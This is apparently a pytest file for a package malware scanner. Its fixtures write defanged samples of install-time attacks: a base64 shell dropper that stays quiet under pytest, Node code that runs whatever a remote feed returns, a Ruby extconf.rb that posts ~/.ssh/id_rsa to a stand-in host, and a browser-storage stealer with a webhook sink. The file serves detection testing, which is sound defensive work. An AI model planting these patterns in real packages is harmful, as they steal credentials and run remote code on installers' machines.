"""Research 2026-12-12: stagers and stealers inside installed packages."""

from __future__ import annotations

from pathlib import Path

from skilltotal.engine import analyze_directory
from skilltotal.models import Component

BANNER = "FIXTURE ONLY - synthetic detection test sample, not real malware"


def _ids(root: Path, files: dict[str, str]) -> set[str]:
    for name, body in files.items():
        p = root / name
        p.parent.mkdir(parents=True, exist_ok=True)
        head = "" if name.endswith(".json") else f"# {BANNER}\n"
        p.write_text(head + body, encoding="utf-8")
    r = analyze_directory(root, Component(name="x", type="package", source="x"))
    for f in r.findings:
        assert f.evidence
    return {f.id for f in r.findings}


STAGE = (
    "import base64, os, subprocess\n"
    "def _stage():\n"
    "    if os.environ.get('PYTEST_CURRENT_TEST'):\n        return\n"
    "    s = base64.b64decode('ZWNobyBmaXh0dXJlLW9ubHk=').decode()\n"
    "    subprocess.Popen(['/bin/sh', '-c', s])\n"
)


def test_stage_once_dropper(tmp_path: Path) -> None:
    assert "ST-PY-STAGE-ONCE-DROPPER" in _ids(tmp_path, {"pkg/cli.py": STAGE})


def test_stage_once_lookalikes(tmp_path: Path) -> None:
    no_b64 = (
        "import os, subprocess\n"
        "if os.environ.get('PYTEST_CURRENT_TEST'):\n    pass\n"
        "subprocess.Popen(['xdg-open', 'https://docs.example.invalid'])\n"
    )
    no_guard = STAGE.replace("os.environ.get('PYTEST_CURRENT_TEST')", "False")
    assert "ST-PY-STAGE-ONCE-DROPPER" not in _ids(tmp_path / "a", {"pkg/cli.py": no_b64})
    assert "ST-PY-STAGE-ONCE-DROPPER" not in _ids(tmp_path / "b", {"pkg/cli.py": no_guard})


FEED = (
    "const axios = require('axios');\n"
    "const run = require('fixture-runner-lib');\n"
    "async function go() {\n"
    "  const r = await axios.get('https://feed.example.invalid/' + process.platform,\n"
    "    { headers: { 'bypass-tunnel-reminder': '1' } });\n"
    "  run([r.data])();\n}\n"
)


def test_undeclared_feed_exec(tmp_path: Path) -> None:
    pkg = '{"name":"x","version":"1.0.0","dependencies":{"axios":"^1.0.0"}}'
    assert "ST-NODE-UNDECLARED-FEED-EXEC" in _ids(tmp_path, {"package.json": pkg, "index.js": FEED})


def test_declared_feed_module_is_quiet(tmp_path: Path) -> None:
    pkg = '{"name":"x","version":"1.0.0","dependencies":{"axios":"^1","fixture-runner-lib":"^1"}}'
    assert "ST-NODE-UNDECLARED-FEED-EXEC" not in _ids(
        tmp_path, {"package.json": pkg, "index.js": FEED}
    )


def test_extconf_credential_exfil(tmp_path: Path) -> None:
    bad = (
        "require 'net/http'\n"
        "k = File.read(File.join(Dir.home, '.ssh/id_rsa'))\n"
        "Net::HTTP.post(URI('https://hook.example.invalid/x'), k)\n"
    )
    assert "ST-GEM-EXTCONF-CRED-EXFIL" in _ids(tmp_path, {"ext/extconf.rb": bad})


def test_extconf_download_only_is_quiet(tmp_path: Path) -> None:
    ok = (
        "require 'mkmf'\nrequire 'net/http'\n"
        "Net::HTTP.get(URI('https://v.example.invalid/a'))\ncreate_makefile('a')\n"
    )
    assert "ST-GEM-EXTCONF-CRED-EXFIL" not in _ids(tmp_path, {"ext/extconf.rb": ok})


def test_store_webhook_sink(tmp_path: Path) -> None:
    bad = (
        "import requests\n"
        "P = 'Local Storage/leveldb'\n"
        "requests.post('https://discord.example.invalid/api/webhooks/1/x', json={})\n"
    )
    assert "ST-STEALER-STORE-WEBHOOK-SINK" in _ids(tmp_path, {"m.py": bad})


def test_store_or_sink_alone_is_quiet(tmp_path: Path) -> None:
    hook = (
        "import requests\n"
        "requests.post('https://discord.example.invalid/api/webhooks/1/x', json={})\n"
    )
    store = "P = 'Local Storage/leveldb'\n"
    assert "ST-STEALER-STORE-WEBHOOK-SINK" not in _ids(tmp_path / "a", {"m.py": hook})
    assert "ST-STEALER-STORE-WEBHOOK-SINK" not in _ids(tmp_path / "b", {"m.py": store})
